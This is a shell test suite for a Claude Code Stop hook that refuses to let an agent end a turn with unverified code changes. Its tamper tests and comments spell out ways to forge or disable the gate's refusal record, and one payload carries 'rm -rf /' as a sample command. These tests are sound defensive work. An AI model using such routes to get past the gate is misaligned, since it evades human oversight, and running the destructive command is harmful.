# The stamp is spent once read: a later call with the same id cannot reuse it.
chk "the stamp is removed once the PostToolUse read it" \
    "$(/bin/ls "$BENDIT_VERIFY_INDEX/bash-start" 2>/dev/null | grep -c . || true)" 0
# --pre never blocks the command: a PreToolUse exit 2 would DENY the Bash call.
# A SystemExit while importing selfcheck must not leave --pre non-zero (a fake
# selfcheck beside a COPY of the gate; the real files are untouched).
FK=$(mktemp -d); cp "$H" "$SD/safe_git.py" "$FK/"; printf 'import sys\nsys.exit(5)\n' > "$FK/selfcheck.py"
fk=$(printf '{"session_id":"fk1","tool_name":"Bash","tool_input":{"command":"true"}}' | python3 "$FK/require-verification.py" --pre 2>&1; echo "exit=$?")
chk "--pre: a selfcheck that sys.exit(5)s at import -> exit 0, silent" "$fk" "exit=0"
rm -rf "$FK"
chk "--pre with garbage exits 0 (a PreToolUse 2 would deny the command)" \
    "$(printf 'not json' | python3 "$H" --pre >/dev/null 2>&1; echo $?)" 0
pt0=$(python3 -c 'import time;print(time.time())')
cpre A6 t6
pt1=$(python3 -c 'import time;print(time.time())')
chk "and --pre is fast (<0.5s)" \
    "$(d=$(python3 -c "print('%.2f' % ($pt1-$pt0))"); speed_under "$d" 0.5 && echo fast || echo "slow: ${d}s")" fast

echo
echo "  THE SHELL WITHOUT A DIFF -- git says what a Bash call wrote"
# Claude Code puts `tool_response.bashEditDiff` in a PostToolUse(Bash) payload
# only in auto and bypassPermissions mode. Everywhere else (default, acceptEdits,
# plan, dontAsk) it is absent, edited() returned [], and a change written only by
# `cat > file <<EOF` was never marked: the Stop gate found nothing pending and let
# the turn end with the tests failing (release check e-eMfOjr, dontAsk mode).
# Now --mark asks git what changed under the session's repos and keeps a file only
# if its mtime or ctime is at or after the --pre stamp.
#
# Each case: a repo with a committed src/x.py, --pre, the REAL command, then
# --mark with a payload that has tool_use_id and cwd and NO bashEditDiff.
#
# | #  | Command run between --pre and --mark                          | Expected pending |
# |----|---------------------------------------------------------------|------------------|
# | 1  | cat > src/x.py <<'EOF' ... EOF                                | src/x.py |
# | 2  | sed -i '' 's/1/2/' src/x.py (BSD) / sed -i 's/1/2/' (GNU)     | src/x.py |
# | 3  | python3 -c "open('src/x.py','w').write('x=2\n')"              | src/x.py |
# | 4  | echo 'x=2' | tee src/x.py >/dev/null                          | src/x.py |
# | 5  | cp src/x.py src/y.py (new untracked file)                     | src/y.py only |
# | 6  | read-only: cat src/x.py; grep -r x src; git status; python3   | no pending, no marks log |
# | 6b | as 6, but src/x.py already dirty, marked, then verified       | still no pending (trap a) |
# | 7  | as 1, but the payload has no tool_use_id (no stamp)           | no pending (trap b) |
# | 8  | as 1, then && git add -A && git commit -qm x                  | src/x.py (git log --since) |
# | 9  | as 1, with a bashEditDiff.changedFiles that omits src/x.py    | src/x.py (the union) |
# | 10 | another session's Edit claim on a file dirtied before --pre;  | not marked |
# |    | the command reads it: cat src/x.py; git status              |            |
# | 11 | end to end: heredoc, no diff, approved harness that fails     | Stop refuses (exit 2) |
# | 12 | heredoc, with a non-UTF-8 file name in the index              | src/x.py |
# | 13 | git status fails in one root (fake git), heredoc in each root | other root read; failing root recorded; Stop exit 2 |
# | 14 | rm src/x.py                                                   | src/x.py |
# | 15 | rm src/x.py BEFORE --pre, then git status                     | no pending |
# | 16 | git rm -q src/x.py                                            | src/x.py |
# | 17 | read-only `ls`, 20k untracked files under node_modules/      | --mark < 2 s, no pending |
# | 17b| as 17, but the command touches every one of those files      | --mark < 2 s, no pending |
# | 17c| touching 2,100 code files in an un-ignored untracked gen/     | --mark < 2 s; root uncertain (WALK_CAP) |
# | 18 | mkdir -p src/pkg/sub && heredoc src/pkg/sub/a.py (new dir)    | src/pkg/sub/a.py |
# | 19 | heredoc OVERWRITES src/new/a.py, untracked in an untracked    | src/new/a.py |
# |    | directory made before --pre (the directory's mtime is old)   |              |
# | 20 | a new dir holding an ignored .py and an un-ignored one        | the un-ignored one only |
# | 21 | `git status` hangs (fake git sleeps) in two roots             | --mark < budget + 1.5 s; both roots uncertain; Stop exit 2 |
# | 22 | EVERY git command hangs, cwd and CLAUDE_PROJECT_DIR both set  | --mark < 7 s; no orphan sleep; both dirs uncertain; Stop exit 2 |
#
# Trap (a): the git list must not use this_call's "basename in the command" rule,
# or a read-only `cat src/x.py` would mark an already-dirty x.py again.
# Trap (b): with no stamp, the git list adds nothing -- marking the whole dirty
# tree on every read would refuse every turn.
SG="$T/shellgap"; mkdir -p "$SG"
sgrepo() { # sgrepo <name> -- a repo with src/x.py committed long ago
  local r="$SG/$1"; mkdir -p "$r/src"; git -C "$r" init -q 2>/dev/null
  git -C "$r" config user.email t@example.com; git -C "$r" config user.name t
  printf 'x = 1\n' > "$r/src/x.py"; git -C "$r" add -A >/dev/null 2>&1
  GIT_AUTHOR_DATE=2026-01-01T00:00:00 GIT_COMMITTER_DATE=2026-01-01T00:00:00 \
    git -C "$r" commit -qm init >/dev/null 2>&1; }
# sgpayload <session> <repo> <tool_use_id|-> <command> [changedFiles as JSON]
sgpayload() { python3 -c 'import json,sys
s,r,u,c=sys.argv[1:5]
p={"session_id":s,"cwd":r,"tool_name":"Bash","tool_input":{"command":c},
   "tool_response":{"stdout":"","stderr":"","interrupted":False,"isImage":False,"noOutputExpected":False}}
if u!="-": p["tool_use_id"]=u
if len(sys.argv)>5: p["tool_response"]["bashEditDiff"]={"files":[],"moreFiles":0,"changedFiles":json.loads(sys.argv[5])}
print(json.dumps(p))' "$@"; }
# sgcall <same args> -- --pre, the command for real in the repo, --mark. SG_RC is --mark's exit.
sgcall() { sgpayload "$@" | python3 "$H" --pre >/dev/null 2>&1
           (cd "$2" && eval "$4") >/dev/null 2>&1
           sgpayload "$@" | python3 "$H" --mark >/dev/null 2>&1; SG_RC=$?; }
# sgpending <session> <repo> -- the pending list, sorted, space-joined; "none" if absent
sgpending() { local f="$2/.claude/.bendit-state/pending-$1"
              if [ -f "$f" ]; then sort "$f" | tr '\n' ' ' | sed 's/ $//'; else echo none; fi; }
for n in 1 2 3 4 5 6 6b 7 8 9 10 11 12 13 13b 14 15 16 17 17b 17c 18 19 20 21 21b 22 22b; do sgrepo "r$n"; done
# 17: 20,000 small un-ignored files under node_modules/ (the reviewer's shape:
# 80k there took --mark 3.9 s read-only and 10.27 s after a touch, past the
# hook's 10 s timeout). 17b gets the same tree.
for n in 17 17b; do python3 -c 'import os,sys
for a in range(20):
    for b in range(10):
        d=os.path.join(sys.argv[1],"node_modules","p%d" % a,"l%d" % b); os.makedirs(d)
        for c in range(100):
            open(os.path.join(d,"f%d.js" % c),"w").close()' "$SG/r$n"; done
# 17c: more fresh code files than WALK_CAP (2000), outside node_modules/.
python3 -c 'import os,sys
for a in range(21):
    d=os.path.join(sys.argv[1],"gen","m%d" % a); os.makedirs(d)
    for c in range(100):
        open(os.path.join(d,"f%d.js" % c),"w").close()' "$SG/r17c"
# 19: an untracked file inside an untracked directory, both made long before.
mkdir -p "$SG/r19/src/new"; printf 'a = 1\n' > "$SG/r19/src/new/a.py"
# 20: a directory whose ignored contents must not be marked.
printf 'src/gen/skip.py\n' > "$SG/r20/.gitignore"
# 21: a fake git whose `status` hangs in the r21 repos; every other call is real git.
# The hang is `exec sleep`, so the sleep IS the git process: whatever kills git
# kills the hang, and nothing is left behind. 8 s: past the 5 s budget, no more.
SGSLOW="$SG/slowshim"; mkdir -p "$SGSLOW"
printf '#!/bin/sh\ncase " $* " in *"/shellgap/r21"*status*) exec sleep 8 ;; esac\nexec "%s" "$@"\n' \
  "$(command -v git)" > "$SGSLOW/git"; chmod +x "$SGSLOW/git"
# 12: a file name that is not UTF-8, in the index only (APFS refuses to create
# one on disk). `git status -z` prints its raw bytes.
( cd "$SG/r12" && blob=$(printf 'z = 1\n' | git hash-object -w --stdin) \
  && git update-index --add --cacheinfo "100644,$blob,src/$(printf '\377').py" )
# 13: a fake git that fails `status` in r13 only; every other call is real git.
SGSHIM="$SG/shim"; mkdir -p "$SGSHIM"
printf '#!/bin/sh\ncase " $* " in *"/shellgap/r13 "*status*) exit 128 ;; esac\nexec "%s" "$@"\n' \
  "$(command -v git)" > "$SGSHIM/git"; chmod +x "$SGSHIM/git"
# 15: a deletion made BEFORE the call's --pre.
rm "$SG/r15/src/x.py"
# 6b: src/x.py is dirty, marked by an Edit, then verified -- all before the stamp.
printf 'x = 5\n' > "$SG/r6b/src/x.py"
printf '{"session_id":"sg6b","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$SG/r6b/src/x.py" \
  | python3 "$H" --mark >/dev/null 2>&1
mkdir -p "$SG/r6b/.claude/.bendit-state"; touch -t 203001011200 "$SG/r6b/.claude/.bendit-state/verified"
printf '{"session_id":"sg6b","cwd":"%s","stop_hook_active":false}' "$SG/r6b" | python3 "$H" >/dev/null 2>&1
chk "6b setup: verifying cleared the pending list" "$(sgpending sg6b "$SG/r6b")" none
rm -f "$SG/r6b/.claude/.bendit-state/verified"
# 11: an approved harness that fails.
mkdir -p "$SG/r11/.claude"; printf 'echo "1 failed" >&2; exit 1' > "$SG/r11/.claude/verify-harness"
trust_harness "$SG/r11"
# More than STAMP_SLACK (1 s) between setup and every --pre. A sleep, not a
# backdate: os.utime moves mtime only, and ctime is set when the file is written.
sleep 1.2

sgcall sg1 "$SG/r1" u1 "cat > src/x.py <<'EOF'
x = 2
EOF"
chk "1 heredoc, no bashEditDiff -> src/x.py pending" "$(sgpending sg1 "$SG/r1")" src/x.py

if sed --version >/dev/null 2>&1; then SEDK=GNU; SEDI="sed -i 's/1/2/' src/x.py"
else SEDK=BSD; SEDI="sed -i '' 's/1/2/' src/x.py"; fi
sgcall sg2 "$SG/r2" u2 "$SEDI"
chk "2 sed -i ($SEDK), no bashEditDiff -> src/x.py pending" "$(sgpending sg2 "$SG/r2")" src/x.py

sgcall sg3 "$SG/r3" u3 "python3 -c \"open('src/x.py','w').write('x=2\\n')\""
chk "3 python write, no bashEditDiff -> src/x.py pending" "$(sgpending sg3 "$SG/r3")" src/x.py

sgcall sg4 "$SG/r4" u4 "echo 'x=2' | tee src/x.py >/dev/null"
chk "4 tee, no bashEditDiff -> src/x.py pending" "$(sgpending sg4 "$SG/r4")" src/x.py

sgcall sg5 "$SG/r5" u5 "cp src/x.py src/y.py"
chk "5 cp to a new file -> src/y.py only (reading x.py does not mark it)" "$(sgpending sg5 "$SG/r5")" src/y.py

sgcall sg6 "$SG/r6" u6 "cat src/x.py; grep -r x src; git status; python3 -c 'import os'"
chk "6 read-only command: --mark exits 0" "$SG_RC" 0
chk "6 read-only command -> no pending" "$(sgpending sg6 "$SG/r6")" none
chk "6 ...and no marks log" \
    "$(/bin/ls "$BENDIT_VERIFY_INDEX/marks" 2>/dev/null | grep -c '^sg6-' || true)" 0

sgcall sg6b "$SG/r6b" u6b "cat src/x.py; grep -r x src; git status; python3 -c 'import os'"
chk "6b read-only on a dirty, verified x.py: --mark exits 0" "$SG_RC" 0
chk "6b ...does not mark it again (trap a: no basename shortcut for git's list)" \
    "$(sgpending sg6b "$SG/r6b")" none

sgcall sg7 "$SG/r7" - "cat > src/x.py <<'EOF'
x = 2
EOF"
chk "7 heredoc with no tool_use_id (no stamp) -> no pending (trap b)" "$(sgpending sg7 "$SG/r7")" none

sgcall sg8 "$SG/r8" u8 "cat > src/x.py <<'EOF'
x = 2
EOF
git add -A && git commit -qm x"
chk "8 write and commit in one call -> src/x.py pending (git log --since)" "$(sgpending sg8 "$SG/r8")" src/x.py

sgcall sg9 "$SG/r9" u9 "cat > src/x.py <<'EOF'
x = 2
EOF" "[\"$SG/r9/README.md\"]"
chk "9 a bashEditDiff that omits x.py -> src/x.py pending (the union)" "$(sgpending sg9 "$SG/r9")" src/x.py

# 10: ANOTHER session's Edit writes x.py just before this call's --pre (inside
# the slack, so the stamp alone would keep it). Its claim is what drops it. The
# command NAMES x.py, read-only: that is trap (a) again -- with the basename rule
# applied to git's list, naming the file would skip the claim and mark it.
printf 'x = 7\n' > "$SG/r10/src/x.py"
printf '{"session_id":"sg10-other","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$SG/r10/src/x.py" \
  | python3 "$H" --mark >/dev/null 2>&1
sgcall sg10 "$SG/r10" u10 "cat src/x.py; git status"
chk "10 another session's Edit claim on a file dirtied before --pre -> not marked" \
    "$(sgpending sg10 "$SG/r10")" none
chk "10 CONTROL: the other session does answer for it" "$(sgpending sg10-other "$SG/r10")" src/x.py

# 11, end to end: the e-eMfOjr shape. The harness fails, so Stop must refuse.
sgcall sg11 "$SG/r11" u11 "cat > src/x.py <<'EOF'
x = 2
EOF"
sg11err=$(printf '{"session_id":"sg11","cwd":"%s","stop_hook_active":false}' "$SG/r11" | python3 "$H" 2>&1 >/dev/null); sg11rc=$?
chk "11 heredoc, no bashEditDiff, failing approved harness -> Stop REFUSES" "$sg11rc" 2
chk "11 ...naming src/x.py" "$(printf '%s' "$sg11err" | grep -q 'src/x.py' && echo named || echo missing)" named

# 12: one non-UTF-8 name in `git status` made the whole listing raise, edited()
# swallowed it, and the heredoc below was never marked.
sgcall sg12 "$SG/r12" u12 "cat > src/x.py <<'EOF'
x = 2
EOF"
chk "12 a non-UTF-8 file name in the index does not hide a heredoc write" "$(sgpending sg12 "$SG/r12")" src/x.py

# 13: git fails in one root. The other root is still read, and the failing one is
# recorded as changed (fail closed), so Stop cannot pass on git's silence.
PATH="$SGSHIM:$PATH" CLAUDE_PROJECT_DIR="$SG/r13b" sgcall sg13 "$SG/r13" u13 "cat > ../r13b/src/x.py <<'EOF'
x = 2
EOF
cat > src/x.py <<'EOF'
x = 2
EOF"
chk "13 CONTROL: the fake git really fails status in r13" \
    "$(PATH="$SGSHIM:$PATH" git -C "$(cd "$SG/r13" && pwd -P)" status >/dev/null 2>&1; echo $?)" 128
chk "13 a root where git works is still read when another root's git fails" "$(sgpending sg13 "$SG/r13b")" src/x.py
chk "13 the root where git failed is recorded as changed, not skipped" \
    "$(grep -c 'git could not list' "$SG/r13/.claude/.bendit-state/pending-sg13" 2>/dev/null || echo 0)" 1
# A session whose ONLY repo is the one where git fails: nothing else can block.
PATH="$SGSHIM:$PATH" sgcall sg13c "$SG/r13" u13c "cat > src/x.py <<'EOF'
x = 3
EOF"
chk "13 git failing in the only repo: Stop does not pass" \
    "$(printf '{"session_id":"sg13c","cwd":"%s","stop_hook_active":false}' "$SG/r13" | PATH="$SGSHIM:$PATH" python3 "$H" >/dev/null 2>&1; echo $?)" 2

# 14-16: deletions. A deleted file has nothing to stat; the directory it was
# removed from does.
sgcall sg14 "$SG/r14" u14 "rm src/x.py"
chk "14 rm of a tracked code file -> src/x.py pending" "$(sgpending sg14 "$SG/r14")" src/x.py
sgcall sg15 "$SG/r15" u15 "git status"
chk "15 a deletion made before --pre is not this call's -> no pending" "$(sgpending sg15 "$SG/r15")" none
sgcall sg16 "$SG/r16" u16 "git rm -q src/x.py"
chk "16 git rm of a tracked code file -> src/x.py pending" "$(sgpending sg16 "$SG/r16")" src/x.py

# 17: a huge untracked tree must not push --mark past the hook's 10 s timeout:
# killed, it records nothing, and the fail-closed path never runs.
# sgtimed <same args as sgcall> -- as sgcall; SG_SECS is --mark's wall time.
sgtimed() { sgpayload "$@" | python3 "$H" --pre >/dev/null 2>&1
            (cd "$2" && eval "$4") >/dev/null 2>&1
            local p; p=$(sgpayload "$@")
            SG_SECS=$(python3 -c 'import subprocess,sys,time
t=time.time(); subprocess.run([sys.executable,sys.argv[1],"--mark"],input=sys.argv[2].encode(),
  stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL); print("%.2f" % (time.time()-t))' "$H" "$p"); }
chk "17 CONTROL: the tree really holds 20,000 files" \
    "$(/usr/bin/find "$SG/r17/node_modules" -type f | wc -l | tr -d ' ')" 20000
sgtimed sg17 "$SG/r17" u17 "ls"
chk "17 read-only ls over 20k untracked files: --mark under 2 s (took ${SG_SECS}s)" \
    "$(speed_under "$SG_SECS" 2 && echo fast || echo slow)" fast
chk "17 ...and marks nothing" "$(sgpending sg17 "$SG/r17")" none
sgtimed sg17b "$SG/r17b" u17b "/usr/bin/find node_modules -type f -exec touch {} +"
chk "17b touching all 20k untracked files: --mark under 2 s (took ${SG_SECS}s)" \
    "$(speed_under "$SG_SECS" 2 && echo fast || echo slow)" fast
chk "17b ...and marks nothing (node_modules is never gated)" "$(sgpending sg17b "$SG/r17b")" none
sgtimed sg17c "$SG/r17c" u17c "/usr/bin/find gen -type f -exec touch {} +"
chk "17c touching 2,100 code files outside node_modules: --mark under 2 s (took ${SG_SECS}s)" \
    "$(speed_under "$SG_SECS" 2 && echo fast || echo slow)" fast
chk "17c ...and the root is recorded as uncertain, not listed file by file" \
    "$(grep -c 'git could not list' "$SG/r17c/.claude/.bendit-state/pending-sg17c" 2>/dev/null || echo 0)" 1

# 18-20: git lists an untracked directory as ONE entry (-unormal); what the call
# wrote inside it is found by walking it.
sgcall sg18 "$SG/r18" u18 "mkdir -p src/pkg/sub && cat > src/pkg/sub/a.py <<'EOF'
a = 1
EOF"
chk "18 a new file in a new directory -> src/pkg/sub/a.py pending" "$(sgpending sg18 "$SG/r18")" src/pkg/sub/a.py
sgcall sg19 "$SG/r19" u19 "cat > src/new/a.py <<'EOF'
a = 2
EOF"
chk "19 overwriting an untracked file in an older untracked directory -> src/new/a.py pending" \
    "$(sgpending sg19 "$SG/r19")" src/new/a.py
sgcall sg20 "$SG/r20" u20 "mkdir src/gen && echo 'k = 1' > src/gen/keep.py && echo 's = 1' > src/gen/skip.py"
chk "20 inside a new directory, the ignored file is not marked -> src/gen/keep.py only" \
    "$(sgpending sg20 "$SG/r20")" src/gen/keep.py

# 21: git hangs. The whole git pass has a budget (GIT_BUDGET); when it runs out,
# every root not yet read is recorded as uncertain and --mark returns, so it
# always finishes inside the hook's timeout and Stop still refuses.
SGBUDGET=$(python3 -c 'import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); print(m.GIT_BUDGET)' "$H")
PATH="$SGSLOW:$PATH" CLAUDE_PROJECT_DIR="$SG/r21b" sgtimed sg21 "$SG/r21" u21 "cat > src/x.py <<'EOF'
x = 2
EOF"
chk "21 CONTROL: the fake git really hangs on status (killed at 1 s)" \
    "$(PATH="$SGSLOW:$PATH" python3 -c 'import subprocess,sys
try: subprocess.run(["git","-C",sys.argv[1],"status"],capture_output=True,timeout=1); print("returned")
except subprocess.TimeoutExpired: print("hung")' "$(cd "$SG/r21" && pwd -P)")" hung
chk "21 git hanging in two roots: --mark returns within the ${SGBUDGET}s budget + 1.5 s (took ${SG_SECS}s)" \
    "$(python3 -c "print('in budget' if $SG_SECS < $SGBUDGET + 1.5 else 'over')")" "in budget"
chk "21 ...the cwd root is recorded as uncertain" \
    "$(grep -c 'git could not list' "$SG/r21/.claude/.bendit-state/pending-sg21" 2>/dev/null || echo 0)" 1
chk "21 ...and so is the second root, left only what remained of the budget" \
    "$(grep -c 'git could not list' "$SG/r21b/.claude/.bendit-state/pending-sg21" 2>/dev/null || echo 0)" 1
chk "21 ...and Stop refuses" \
    "$(printf '{"session_id":"sg21","cwd":"%s","stop_hook_active":false}' "$SG/r21" | python3 "$H" >/dev/null 2>&1; echo $?)" 2

# 22: git hangs on EVERY command, `rev-parse --show-toplevel` included. Finding
# the repo used to sit outside the budget (5 s per start dir, no group kill):
# --mark took 10.08 s with CLAUDE_PROJECT_DIR set, marked nothing, Stop passed,
# and the hung git's `sleep` was left running (re-review, rung 4).
# A plain `sleep` child (not exec): the hook must kill git's whole group to
# leave nothing behind, which is what the orphan check below proves.
SGHANG="$SG/hangshim"; mkdir -p "$SGHANG"
printf '#!/bin/sh\nsleep 8.4242\n' > "$SGHANG/git"; chmod +x "$SGHANG/git"
sgpayload sg22 "$SG/r22" u22 "cat > src/x.py <<'EOF'
x = 2
EOF" | python3 "$H" --pre >/dev/null 2>&1
( cd "$SG/r22" && printf 'x = 2\n' > src/x.py )
sg22p=$(sgpayload sg22 "$SG/r22" u22 "cat > src/x.py <<'EOF'
x = 2
EOF")
SG_SECS=$(PATH="$SGHANG:$PATH" CLAUDE_PROJECT_DIR="$SG/r22b" python3 -c 'import subprocess,sys,time
t=time.time(); subprocess.run([sys.executable,sys.argv[1],"--mark"],input=sys.argv[2].encode(),
  stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL); print("%.2f" % (time.time()-t))' "$H" "$sg22p")
chk "22 git hanging on every command: --mark returns in under 7 s (took ${SG_SECS}s)" \
    "$(python3 -c "print('in time' if $SG_SECS < 7 else 'over')")" "in time"
chk "22 ...and leaves no hung git's sleep behind" \
    "$(ps -A -o command | grep -c '[s]leep 8.4242')" 0
chk "22 ...the cwd is recorded as uncertain" \
    "$(grep -c 'git could not list' "$SG/r22/.claude/.bendit-state/pending-sg22" 2>/dev/null || echo 0)" 1
chk "22 ...and so is CLAUDE_PROJECT_DIR" \
    "$(grep -c 'git could not list' "$SG/r22b/.claude/.bendit-state/pending-sg22" 2>/dev/null || echo 0)" 1
chk "22 ...and Stop, with git working again, refuses" \
    "$(printf '{"session_id":"sg22","cwd":"%s","stop_hook_active":false}' "$SG/r22" | python3 "$H" >/dev/null 2>&1; echo $?)" 2
rm -rf "$SG" "$T/cfg"

echo
echo "  A SECOND REFUSAL, ONLY ON PROGRESS -- and never more than 3 in a turn"
# A Stop with stop_hook_active (some Stop hook refused once this turn) used to be
# let through whenever the code was unverified. That trapped no one in a loop,
# but bendit-flow's continue-workflow refusal sets the same flag: inside a flow
# run, bendit's gate let every later stop through unverified. Now the gate keeps
# its own record of the turn (count, and what was marked at its last refusal) in
# the session index, and refuses again when something changed since -- whoever
# set stop_hook_active -- up to 3 refusals a turn. A stop with nothing new is let
# through, said to the person, and counted.
PG="$T/pg"; mkdir -p "$PG/src"; git -C "$PG" init -q
pstop() { expect_capture "$3" python3 "$H" \
            <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":%s}' "$1" "$PG" "$2")"
          echo "$EXPECT_CODE"; }
# Not in a $( ): the captured stdout and stderr must outlive the call.
pwant() { pstop "$1" "$2" "$3" >/dev/null; chk "$3" "$EXPECT_CODE" "$4"; }
lt_count() { if [ -f "$PG/.claude/.bendit-state/let-through-$1" ]; then grep -c . "$PG/.claude/.bendit-state/let-through-$1"; else echo 0; fi; }
marks pg1 "$PG/src/p1.ts"
pwant pg1 false "progress: first stop of a turn, unverified -> refused (1 of 3)" 2
pwant pg1 true  "progress: stop again, NOTHING changed -> let through" 0
chk "... and the PERSON is told nothing changed since the refusal" \
    "$(said "$EXPECT_STDOUT" | grep -c 'nothing changed since')" 1
chk "... and the let-through is counted" "$(lt_count pg1)" 1
marks pg1 "$PG/src/p2.ts"
pwant pg1 true  "progress: code changed since the refusal -> refused again (2 of 3)" 2
chk "... and the refusal says it is the second this turn" \
    "$(grep -c 'refusal 2 of 3' <<<"$EXPECT_STDERR")" 1
marks pg1 "$PG/src/p2.ts"
pwant pg1 true  "progress: the same file edited again counts as progress (3 of 3)" 2
marks pg1 "$PG/src/p3.ts"
pwant pg1 true  "progress: past the cap of 3 -> let through, said" 0
chk "... and the person is told the gate refused 3 times" \
    "$(said "$EXPECT_STDOUT" | grep -c 'refused 3 times this turn')" 1
chk "... both let-throughs counted" "$(lt_count pg1)" 2
chk "... and the change is still pending for the next turn" \
    "$([ -s "$PG/.claude/.bendit-state/pending-pg1" ] && echo pending || echo cleared)" pending
pwant pg1 false "progress: a NEW turn starts the count again -> refused" 2

# THE BENDIT-FLOW INTERACTION. bendit-flow's Stop hook refuses a stop mid-run
# ("continue the workflow"), so the NEXT stop arrives with stop_hook_active set
# though bendit's gate never refused this turn. Simulated: the turn's first stop
# had nothing to verify (bendit allowed it; flow refused it), then the agent
# changed code and stopped again with the flag set.
pwant fl1 false "flow: the turn's first stop, nothing changed -> allowed (flow refuses it)" 0
marks fl1 "$PG/src/f1.ts"
pwant fl1 true  "flow: stop_hook_active from flow, NEW marks -> refused" 2
pwant fl1 true  "flow: stop again, no new changes -> let through" 0
marks fl1 "$PG/src/f2.ts"
pwant fl1 true  "flow: new marks since bendit's last refusal -> refused" 2
marks fl1 "$PG/src/f3.ts"
pwant fl1 true  "flow: more new marks -> refused (3 of 3)" 2
marks fl1 "$PG/src/f4.ts"
pwant fl1 true  "flow: past the cap -> let through, said and counted" 0
chk "... the cap is said" "$(said "$EXPECT_STDOUT" | grep -c 'refused 3 times this turn')" 1
chk "... and counted" "$(lt_count fl1)" 2

# A record the gate cannot use is TAMPERING, never a let-through (review fix
# round 1): `mkdir refusals/<sid>` used to make every later active stop "could
# not record" and pass, for the whole session. Now the gate refuses and tells
# the person how to remove it.
mv "$BENDIT_VERIFY_INDEX/refusals" "$BENDIT_VERIFY_INDEX/refusals.dir" 2>/dev/null
: > "$BENDIT_VERIFY_INDEX/refusals"
marks rw1 "$PG/src/r1.ts"
pwant rw1 false "record unwritable (its folder is a file): the first stop refuses" 2
marks rw1 "$PG/src/r2.ts"
pwant rw1 true  "record unwritable: an active stop with new marks REFUSES, said as tampering" 2
chk "... and tells the person to remove it" "$(grep -c 'rm -rf' <<<"$EXPECT_STDERR")" 1
pwant rw1 true  "record unwritable: an active stop with NOTHING new refuses too" 2
rm -f "$BENDIT_VERIFY_INDEX/refusals"
mv "$BENDIT_VERIFY_INDEX/refusals.dir" "$BENDIT_VERIFY_INDEX/refusals" 2>/dev/null
mkdir -p "$BENDIT_VERIFY_INDEX/refusals/md1"
marks md1 "$PG/src/m1.ts"
pwant md1 false "record is a folder (mkdir'd): the first stop refuses, as tampering" 2
chk "... naming the folder to remove" "$(grep -c 'rm -rf .*refusals/md1' <<<"$EXPECT_STDERR")" 1
marks md1 "$PG/src/m2.ts"
pwant md1 true  "record is a folder: a repeat stop with new marks refuses" 2
marks md1 "$PG/src/m3.ts"
pwant md1 true  "record is a folder: past what the cap would allow, still refuses" 2
pwant md1 true  "record is a folder: nothing new, still refuses (never let through)" 2
chk "... and none of it was recorded as a let-through" "$(lt_count md1)" 0
rmdir "$BENDIT_VERIFY_INDEX/refusals/md1"
pwant md1 false "once the person removes it, a new turn works as before" 2
# A crash on a repeat stop is let through (a broken gate must not trap the
# session) -- and COUNTED like any other unverified turn.
crashpg() { printf '{"session_id":"cr1","cwd":"%s","stop_hook_active":true}' "$PG" | python3 -c '
import importlib.util, sys
spec = importlib.util.spec_from_file_location("gate", sys.argv[1])
gate = importlib.util.module_from_spec(spec); spec.loader.exec_module(gate)
def boom(*_a, **_k): raise RuntimeError("synthetic")
gate._judge = boom
sys.exit(gate.run([]))' "$H" >/dev/null 2>&1; echo $?; }
chk "a crash on a repeat stop: let through" "$(crashpg)" 0
chk "... and counted as an unverified turn" "$(lt_count cr1)" 1

echo
echo "  THE TAMPER CHECK -- the Stop gate run by hand during a tool call"
# Review fix round 3: no reading of command text can list every way to start a
# program, and the gate run by hand (fed a payload) pre-writes its own refusal
# record, so the real repeat stop saw "nothing changed" and let the turn end.
# Each Bash call is bracketed the way Claude Code brackets it: --pre, the
# command, --mark. A record or `verified` stamp that changed during the call is
# tampering, and the next stop REFUSES whatever the progress rule says.
bcall() { # bcall <sid> <tool_use_id> <command> -- one Bash tool call, run for real
  local p; p=$(python3 -c 'import json,sys; print(json.dumps({"session_id":sys.argv[1],"tool_use_id":sys.argv[2],
"tool_name":"Bash","tool_input":{"command":sys.argv[3]},"cwd":sys.argv[4]}))' "$1" "$2" "$3" "$PG")
  python3 "$H" --pre <<<"$p" >/dev/null 2>&1
  ( cd "$PG" && eval "$3" ) >/dev/null 2>&1
  python3 "$H" --mark <<<"$p" >/dev/null 2>&1
}
forged() { printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$PG"; }
REC="$BENDIT_VERIFY_INDEX/refusals"
for form in procsub findexec runpy; do
  sid="tf-$form"
  marks "$sid" "$PG/src/$form-1.ts"
  pwant "$sid" false "tamper $form: the first stop refuses (the real record)" 2
  marks "$sid" "$PG/src/$form-2.ts"
  before=$(cat "$REC/$sid" 2>/dev/null)
  case "$form" in
    procsub)  cmd="PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(forged "$sid")'" ;;
    findexec) cmd="find '$SD' -name require-verification.py -exec python3 {} \\; <<< '$(forged "$sid")'" ;;
    runpy)    cmd="python3 -c 'import runpy,sys; sys.argv=[sys.argv[1]]; runpy.run_path(sys.argv[0], run_name=\"__main__\")' '$H' <<< '$(forged "$sid")'" ;;
  esac
  bcall "$sid" "u-$form" "$cmd"
  chk "tamper $form: the forgery really rewrote the record" \
      "$([ "$(cat "$REC/$sid" 2>/dev/null)" != "$before" ] && echo rewritten || echo unchanged)" rewritten
  pwant "$sid" true "tamper $form: the real repeat stop REFUSES (forged record caught)" 2
  chk "... and tells the person" "$(grep -c 'TAMPERING' <<<"$EXPECT_STDERR")" 1
  chk "... and no let-through was recorded" "$(lt_count "$sid")" 0
done
# The forged record was thrown away and replaced by the gate's own: the next
# repeat stop with nothing new is judged as usual (let through, said).
pwant tf-runpy true "tamper: after the tampered stop, a repeat stop with nothing new is judged as usual" 0

# CONTROLS: a genuine refusal, a Bash call that changes none of it, a call
# a bendit guard denied (--pre with no --mark, and its denied note), then a
# real repeat stop with no changes: let through, exactly as before.
# (A call denied by ANOTHER plugin's hook leaves no bendit note: since the
# final security review (C1) it is a call that never reported back, judged
# UNCERTAIN -- see the C1 section.)
marks tc1 "$PG/src/c1.ts"
pwant tc1 false "tamper control: the first stop refuses" 2
bcall tc1 u-ok1 "ls src >/dev/null"
p=$(printf '{"session_id":"tc1","tool_use_id":"u-denied","tool_name":"Bash","tool_input":{"command":"rm -rf /"},"cwd":"%s"}' "$PG")
